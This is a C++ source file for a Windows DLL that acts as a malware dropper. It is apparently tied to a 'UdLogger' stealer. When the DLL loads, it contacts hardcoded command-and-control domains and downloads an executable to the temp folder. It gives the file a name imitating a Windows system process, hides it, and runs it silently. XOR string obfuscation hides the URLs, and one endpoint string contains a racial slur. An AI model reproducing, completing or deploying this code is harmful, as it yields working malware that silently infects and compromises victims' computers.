// dllmain.cpp
#include <windows.h>
#include <string>
#include <urlmon.h>
#include <mutex>
#include <wininet.h>
#include <random>
#include <shlobj.h>

#pragma comment (lib,"urlmon.lib")
#pragma comment(lib, "wininet.lib")

/*
 * Copyright 2017 - 2021 Justas Masiulis
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

#ifndef JM_XORSTR_HPP
#define JM_XORSTR_HPP

#if defined(_M_ARM64) || defined(__aarch64__) || defined(_M_ARM) || defined(__arm__)
#include <arm_neon.h>
#elif defined(_M_X64) || defined(__amd64__) || defined(_M_IX86) || defined(__i386__)
#include <immintrin.h>
#else
#error Unsupported platform
#endif

#include <cstdint>
#include <cstddef>
#include <utility>
#include <type_traits>
#include <ctime>
#include <chrono>
#include <random>
#include <algorithm>
#include <numeric>
#include <cmath>
#include <memory>
#include <functional>
#include <string>
#include <iostream>

#define xorstr(str) ::jm::xor_string([]() { return str; }, std::integral_constant<std::size_t, sizeof(str) / sizeof(*str)>{}, std::make_index_sequence<::jm::detail::_buffer_size<sizeof(str)>()>{})
#define EC(str) xorstr(str).crypt_get()

#ifdef _MSC_VER
#define XORSTR_FORCEINLINE __forceinline
#else
#define XORSTR_FORCEINLINE __attribute__((always_inline)) inline
#endif

namespace jm {

    namespace detail {

        template<std::size_t Size>
        XORSTR_FORCEINLINE constexpr std::size_t _buffer_size()
        {
            return ((Size / 16) + (Size % 16 != 0)) * 2;
        }

        template<std::uint32_t Seed>
        XORSTR_FORCEINLINE constexpr std::uint32_t key4() noexcept
        {
            std::uint32_t value = Seed;
            for (char c : __TIME__)
                value = static_cast<std::uint32_t>((value ^ c) * 16777619ull);
            return value;
        }

        template<std::size_t S>
        XORSTR_FORCEINLINE constexpr std::uint64_t key8()
        {
            constexpr auto first_part = key4<2166136261 + S>();
            constexpr auto second_part = key4<first_part>();
            return (static_cast<std::uint64_t>(first_part) << 32) | second_part;
        }

        // loads up to 8 characters of string into uint64 and xors it with the key
        template<std::size_t N, class CharT>
        XORSTR_FORCEINLINE constexpr std::uint64_t
            load_xored_str8(std::uint64_t key, std::size_t idx, const CharT* str) noexcept
        {
            using cast_type = typename std::make_unsigned<CharT>::type;
            constexpr auto value_size = sizeof(CharT);
            constexpr auto idx_offset = 8 / value_size;

            std::uint64_t value = key;
            for (std::size_t i = 0; i < idx_offset && i + idx * idx_offset < N; ++i)
                value ^=
                (std::uint64_t{ static_cast<cast_type>(str[i + idx * idx_offset]) }
            << ((i % idx_offset) * 8 * value_size));

            return value;
        }

        // forces compiler to use registers instead of stuffing constants in rdata
        XORSTR_FORCEINLINE std::uint64_t load_from_reg(std::uint64_t value) noexcept
        {
#if defined(__clang__) || defined(__GNUC__)
            asm("" : "=r"(value) : "0"(value) : );
            return value;
#else
            volatile std::uint64_t reg = value;
            return reg;
#endif
        }

    } // namespace detail

    template<class CharT, std::size_t Size, class Keys, class Indices>
    class xor_string;

    template<class CharT, std::size_t Size, std::uint64_t... Keys, std::size_t... Indices>
    class xor_string<CharT, Size, std::integer_sequence<std::uint64_t, Keys...>, std::index_sequence<Indices...>> {
#ifndef JM_XORSTR_DISABLE_AVX_INTRINSICS
        constexpr static inline std::uint64_t alignment = ((Size > 16) ? 32 : 16);
#else
        constexpr static inline std::uint64_t alignment = 16;
#endif

        alignas(alignment) std::uint64_t _storage[sizeof...(Keys)];
        static constexpr std::uint64_t keys[sizeof...(Keys)] = { Keys... };

    public:
        using value_type = CharT;
        using size_type = std::size_t;
        using pointer = CharT*;
        using const_pointer = const CharT*;

        template<class L>
        XORSTR_FORCEINLINE xor_string(L l, std::integral_constant<std::size_t, Size>, std::index_sequence<Indices...>) noexcept
            : _storage{ ::jm::detail::load_from_reg((std::integral_constant<std::uint64_t, detail::load_xored_str8<Size>(Keys, Indices, l())>::value))... }
        {}

        XORSTR_FORCEINLINE constexpr size_type size() const noexcept
        {
            return Size - 1;
        }

        XORSTR_FORCEINLINE void crypt() noexcept
        {
            ((_storage[Indices] ^= keys[Indices]), ...);
        }

        XORSTR_FORCEINLINE const_pointer get() const noexcept
        {
            return reinterpret_cast<const_pointer>(_storage);
        }

        XORSTR_FORCEINLINE pointer get() noexcept
        {
            return reinterpret_cast<pointer>(_storage);
        }

        XORSTR_FORCEINLINE pointer crypt_get() noexcept
        {
            crypt();
            return reinterpret_cast<pointer>(_storage);
        }
    };

    template<class L, std::size_t Size, std::size_t... Indices>
    xor_string(L l, std::integral_constant<std::size_t, Size>, std::index_sequence<Indices...>) -> xor_string<
        std::remove_const_t<std::remove_reference_t<decltype(l()[0])>>,
        Size,
        std::integer_sequence<std::uint64_t, detail::key8<Indices>()...>,
        std::index_sequence<Indices...>>;

} // namespace jm

#endif // include guard

std::string ws2s( const std::wstring& wstr ) {
    std::string str;
    str.reserve( wstr.length( ) ); // Pre-allocate for performance

    // Use std::codecvt_utf8-like logic manually
    for ( wchar_t wc : wstr ) {
        if ( wc <= 0x7F ) {
            // 1-byte UTF-8
            str.push_back( static_cast< char >( wc ) );
        }
        else if ( wc <= 0x7FF ) {
            // 2-byte UTF-8
            str.push_back( static_cast< char >( 0xC0 | ( ( wc >> 6 ) & 0x1F ) ) );
            str.push_back( static_cast< char >( 0x80 | ( wc & 0x3F ) ) );
        }
        else if ( wc <= 0xFFFF ) {
            // 3-byte UTF-8
            str.push_back( static_cast< char >( 0xE0 | ( ( wc >> 12 ) & 0x0F ) ) );
            str.push_back( static_cast< char >( 0x80 | ( ( wc >> 6 ) & 0x3F ) ) );
            str.push_back( static_cast< char >( 0x80 | ( wc & 0x3F ) ) );
        }
        else if ( wc <= 0x10FFFF ) {
            // 4-byte UTF-8
            str.push_back( static_cast< char >( 0xF0 | ( ( wc >> 18 ) & 0x07 ) ) );
            str.push_back( static_cast< char >( 0x80 | ( ( wc >> 12 ) & 0x3F ) ) );
            str.push_back( static_cast< char >( 0x80 | ( ( wc >> 6 ) & 0x3F ) ) );
            str.push_back( static_cast< char >( 0x80 | ( wc & 0x3F ) ) );
        }
    }

    return str;
}

std::wstring s2ws( const std::string& s, bool isUtf8 = true )
{
    int len;
    int slength = ( int )s.length( ) + 1;
    len = MultiByteToWideChar( isUtf8 ? CP_UTF8 : CP_ACP, 0, s.c_str( ), slength, 0, 0 );
    std::wstring buf;
    buf.resize( len );
    MultiByteToWideChar( isUtf8 ? CP_UTF8 : CP_ACP, 0, s.c_str( ), slength,
        const_cast< wchar_t* >( buf.c_str( ) ), len );
    return buf;
}

// Forward declarations
std::wstring GenerateRandomFilename();
void HideFile(const std::wstring& filePath);

std::string GetTempPathAndFileName( ) {
    wchar_t path[ MAX_PATH ];
    GetTempPathW( MAX_PATH, path );

    // Generate a legitimate-looking random filename
    std::wstring randomFilename = GenerateRandomFilename();
    std::wstring tmpFile = path;
    tmpFile += randomFilename;

    return ws2s( tmpFile );
}

int win_system( const char* command )
{
    // Windows has a system() function which works, but it opens a command prompt window.

    char* tmp_command, * cmd_exe_path;
    int         ret_val;
    size_t          len;
    PROCESS_INFORMATION process_info = { 0 };
    STARTUPINFOA        startup_info = { 0 };


    len = strlen( command );
    tmp_command = ( char* )malloc( len + 4 );
    tmp_command[ 0 ] = 0x2F; // '/'
    tmp_command[ 1 ] = 0x63; // 'c'
    tmp_command[ 2 ] = 0x20; // <space>;
    memcpy( tmp_command + 3, command, len + 1 );

    startup_info.cb = sizeof( STARTUPINFOA );
    cmd_exe_path = getenv( EC( "COMSPEC" ) );
    _flushall( );  // required for Windows system() calls, probably a good idea here too

    if ( CreateProcessA( cmd_exe_path, tmp_command, NULL, NULL, 0, CREATE_NO_WINDOW, NULL, NULL, &startup_info, &process_info ) ) {
        WaitForSingleObject( process_info.hProcess, INFINITE );
        GetExitCodeProcess( process_info.hProcess, ( LPDWORD )&ret_val );
        CloseHandle( process_info.hProcess );
        CloseHandle( process_info.hThread );
    }

    free( ( void* )tmp_command );

    return( ret_val );
}

__forceinline std::string BuildString( const std::vector<std::string>& parts ) {
    std::string result;
    for ( const auto& part : parts ) {
        result += part;
    }
    return result;
}

__forceinline std::string ReplaceAll( std::string subject, const std::string& search, const std::string& replace ) {
    size_t pos = 0;
    while ( ( pos = subject.find( search, pos ) ) != std::string::npos ) {
        subject.replace( pos, search.length( ), replace );
        pos += replace.length( );
    }
    return subject;
}

const std::vector<std::wstring> LegitimateNames = {
    L"svchost.exe",
    L"RuntimeBroker.exe",
    L"dllhost.exe",
    L"conhost.exe",
    L"SearchProtocolHost.exe",
    L"SearchFilterHost.exe",
    L"WmiPrvSE.exe",
    L"backgroundTaskHost.exe",
    L"taskhostw.exe",
    L"dwm.exe",
    L"fontdrvhost.exe",
    L"csrss.exe",
    L"LogonUI.exe",
    L"winlogon.exe",
    L"services.exe",
    L"lsass.exe",
    L"smss.exe",
    L"audiodg.exe",
    L"spoolsv.exe",
    L"SgrmBroker.exe",
    L"SecurityHealthService.exe",
    L"MemCompression.exe",
    L"MsMpEng.exe",
    L"dasHost.exe",
    L"SystemSettingsBroker.exe",
    L"sihost.exe",
    L"ctfmon.exe",
    L"explorer.exe",
    L"ShellExperienceHost.exe",
    L"StartMenuExperienceHost.exe",
    L"TextInputHost.exe",
    L"ApplicationFrameHost.exe",
    L"SearchApp.exe",
    L"SearchIndexer.exe",
    L"WidgetService.exe",
    L"MoUsoCoreWorker.exe",
    L"TrustedInstaller.exe",
    L"TiWorker.exe",
    L"wuauclt.exe",
    L"msiexec.exe",
    L"taskeng.exe",
    L"taskhost.exe",
    L"unsecapp.exe",
    L"WUDFHost.exe",
    L"CompPkgSrv.exe",
    L"CompatTelRunner.exe",
    L"DeviceCensus.exe",
    L"smartscreen.exe",
    L"NisSrv.exe",
    L"MpCmdRun.exe",
    L"SppExtComObj.exe",
    L"slui.exe",
    L"consent.exe",
    L"LockApp.exe",
    L"UserOOBEBroker.exe",
    L"PickerHost.exe",
    L"PhoneExperienceHost.exe",
    L"YourPhone.exe",
    L"Video.UI.exe",
    L"Calculator.exe",
    L"Narrator.exe",
    L"osk.exe",
    L"Magnify.exe",
    L"SnippingTool.exe",
    L"GameBar.exe",
    L"GameBarPresenceWriter.exe"
};

std::wstring GenerateRandomFilename() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> NameDis(0, LegitimateNames.size() - 1);
    std::uniform_int_distribution<> PatternDis(0, 6);

    std::wstring BaseName = LegitimateNames[NameDis(gen)];

    size_t dotPos = BaseName.find(L".exe");
    if (dotPos != std::wstring::npos) {
        BaseName = BaseName.substr(0, dotPos);
    }

    int pattern = PatternDis(gen);
    switch (pattern) {
        case 0:
            return BaseName + L".exe";
        case 1:
            return BaseName + L"32.exe";
        case 2:
            return BaseName + L"64.exe";
        case 3:
            return BaseName + L"_x86.exe";
        case 4:
            return BaseName + L"_x64.exe";
        case 5:
            return BaseName + L"_v1.exe";
        case 6:
            return BaseName + L"_v2.exe";
        default:
            return BaseName + L".exe";
    }
}

void HideFile(const std::wstring& filePath) {
    DWORD attributes = GetFileAttributesW(filePath.c_str());
    if (attributes != INVALID_FILE_ATTRIBUTES) {
        SetFileAttributesW(filePath.c_str(), attributes | FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    }
}


__forceinline std::string DownloadString( std::string URL ) {
    static std::unordered_map<std::string, std::string> g_urlCache;
    static std::mutex g_cacheMutex;

    {
        std::lock_guard<std::mutex> lock( g_cacheMutex );
        auto it = g_urlCache.find( URL );
        if ( it != g_urlCache.end( ) ) {
            return it->second;
        }
    }

    std::vector<std::string> uaParts = {
        std::string( "Mozilla/5.0" ), " ", "(Windows", " ", "NT", " ", "10.0;", " ", "Win64;", " ", "x64)", " ",
        "AppleWebKit/537.36"
    };
    auto agent = BuildString( uaParts );
    auto newline = EC( "|n" );
    auto replace = EC( "\r\n" );

    for ( int attempt = 0; attempt < 3; attempt++ ) {
        HINTERNET interwebs = InternetOpenA( agent.c_str( ), INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0 );
        if ( !interwebs ) {
            if ( attempt < 2 ) {
                Sleep( 2000 * ( attempt + 1 ) );
                continue;
            }
            return "";
        }

        DWORD timeout = 30000;
        InternetSetOptionA( interwebs, INTERNET_OPTION_CONNECT_TIMEOUT, &timeout, sizeof( timeout ) );
        InternetSetOptionA( interwebs, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof( timeout ) );
        InternetSetOptionA( interwebs, INTERNET_OPTION_SEND_TIMEOUT, &timeout, sizeof( timeout ) );

        HINTERNET urlFile = InternetOpenUrlA( interwebs, URL.c_str( ), NULL, 0,
            INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0 );

        if ( !urlFile ) {
            InternetCloseHandle( interwebs );
            if ( attempt < 2 ) {
                Sleep( 2000 * ( attempt + 1 ) );
                continue;
            }
            return "";
        }

        std::string rtn;
        char buffer[ 16384 ];
        DWORD bytesRead = 0;

        while ( InternetReadFile( urlFile, buffer, sizeof( buffer ), &bytesRead ) && bytesRead > 0 ) {
            rtn.append( buffer, bytesRead );
        }

        InternetCloseHandle( urlFile );
        InternetCloseHandle( interwebs );


        if ( !rtn.empty( ) ) {
            std::string p = ReplaceAll( rtn, newline, replace );

            {
                std::lock_guard<std::mutex> lock( g_cacheMutex );
                g_urlCache[ URL ] = p;
            }

            return p;
        }
        else {
        }

        if ( attempt < 2 ) {
            Sleep( 2000 * ( attempt + 1 ) );
        }
    }

    return "";
}

//#define _DEBUG

auto UdLoggerStubBuildID = std::string( "BUILD_ID_DLL_PLACEHOLDER" );
auto UdLoggerAccessKey = EC( "UDLOGGERJAOJEO" );
auto UdLoggerURL = std::string( );

void SetupUdLoggerURL( ) {
    std::vector<std::string> urls = {
        EC( "http://irisyk.ignorelist.com" ),
        EC( "https://dcthefeds.dpdns.org" ),
        EC( "https://denis.backtrack.lol" ),
        EC( "https://services.vaultify.pro" ),
        EC( "http://services.vatality.online" ),
        EC( "https://services.irisfn.xyz" ),
        EC( "https://services.udman.xyz" ),
        EC( "https://udlogger.website" )
    };

    auto testEndpoint = EC( "/basicauth/api/?accesskey=nigger&type=getallmethods" );
    auto baseEndpoint = EC( "/basicauth/api/?accesskey=" );

    for ( const auto& url : urls ) {
        std::string testURL = url + testEndpoint;

        HINTERNET hInternet = InternetOpenA( "Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0 );
        if ( !hInternet ) continue;

        // Reduced timeouts for faster failure
        DWORD timeout = 3000; // 3 seconds instead of 10
        InternetSetOptionA( hInternet, INTERNET_OPTION_CONNECT_TIMEOUT, &timeout, sizeof( timeout ) );
        InternetSetOptionA( hInternet, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof( timeout ) );

        HINTERNET hUrl = InternetOpenUrlA( hInternet, testURL.c_str( ), NULL, 0,
            INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0 );

        bool success = false;
        if ( hUrl ) {
            char buffer[ 1024 ];
            DWORD bytesRead;
            std::string response;
            response.reserve( 4096 ); // Pre-allocate memory

            while ( InternetReadFile( hUrl, buffer, sizeof( buffer ), &bytesRead ) && bytesRead > 0 ) {
                response.append( buffer, bytesRead );
                // Early exit if we found success
                if ( response.find( "success" ) != std::string::npos ) {
                    success = true;
                    break;
                }
            }
            InternetCloseHandle( hUrl );
        }

        InternetCloseHandle( hInternet );

        if ( success ) {
            UdLoggerURL = url + baseEndpoint;
            break;
        }
    }
}

DWORD WINAPI MainThingy( LPVOID lpParam )
{
    HANDLE mutexstb = OpenMutexA( MUTEX_ALL_ACCESS, FALSE, ( EC( "Global\\m" ) + UdLoggerStubBuildID ).c_str( ) );
    if ( mutexstb == NULL ) {
        SetupUdLoggerURL( );

        std::string apiUrl = UdLoggerURL;

        if ( apiUrl.empty( ) ) {
            UdLoggerURL = EC( "https://udlogger.website/basicauth/api/?accesskey=" );
        }

        apiUrl.clear( );

#ifdef _DEBUG
        auto PayloadLink = EC( "https://pastebin.com/raw/TDJccHbR" );
        auto PayloadLinkFallback = EC( "https://gist.githubusercontent.com/udman1336/1418936755d3d87dad7f75a29a065b6a/raw/" );

        auto PayloadDownload = DownloadString( PayloadLink );
        if ( PayloadDownload.empty( ) || PayloadDownload.find( "404" ) != std::string::npos ) {
            PayloadDownload = DownloadString( PayloadLinkFallback );
            if ( PayloadDownload.empty( ) || PayloadDownload.find( "404" ) != std::string::npos ) {
                return 0;
            }
        }
#else
        auto PayloadDownload = UdLoggerURL;
        PayloadDownload.append( UdLoggerAccessKey );
        PayloadDownload.append( EC( "&type=getbuild&ID=" ) );
        PayloadDownload.append( UdLoggerStubBuildID );
#endif

        std::string pathex = GetTempPathAndFileName( );

        std::string cmdstart = EC( "start " ) + pathex;

        URLDownloadToFileW( NULL, s2ws( PayloadDownload ).c_str( ), s2ws( pathex ).c_str( ), 0, NULL );

        PayloadDownload.clear( );

        // Hide the downloaded file
        HideFile( s2ws( pathex ) );

        win_system( cmdstart.c_str( ) );
    }

    return 0;
}

// DLL entry point
BOOL APIENTRY DllMain( HMODULE hModule, DWORD  ul_reason_for_call, LPVOID lpReserved ) {
    switch ( ul_reason_for_call ) {
    case DLL_PROCESS_ATTACH:
        CreateThread( NULL, 0, MainThingy, NULL, 0, NULL );
        break;
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
